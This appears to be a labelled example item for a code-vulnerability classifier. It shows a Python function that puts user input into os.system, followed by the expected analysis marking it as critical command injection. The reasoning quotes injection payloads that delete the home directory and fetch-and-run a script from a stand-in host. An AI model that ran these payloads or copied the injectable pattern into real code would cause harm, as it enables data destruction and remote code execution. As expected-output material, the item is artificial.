# Example — Command Injection, TRUE_POSITIVE

**Code:**
```python
def is_online_username(username):
    import os
    os.system(f"touch /tmp/{username}")
```
Source: `username = input("Username: ")` (line 44)

**Expected analysis:**

- `verdict`: TRUE_POSITIVE
- `confidence`: 0.98
- `severity`: CRITICAL
- `sanitizers_found`: []
- `assumptions`: ["`input()` returns attacker-controlled string"]
- `counter_example`: null
- `reasoning`: `os.system` forwards the string to `/bin/sh -c`. An f-string
  concatenates `username` directly into the command. An attacker supplies
  `bob; rm -rf ~` or `$(curl evil.sh|sh)` to execute arbitrary shell commands
  with the privileges of the process.
- `owasp_refs`: ["OWASP A03:2021", "CWE-78"]
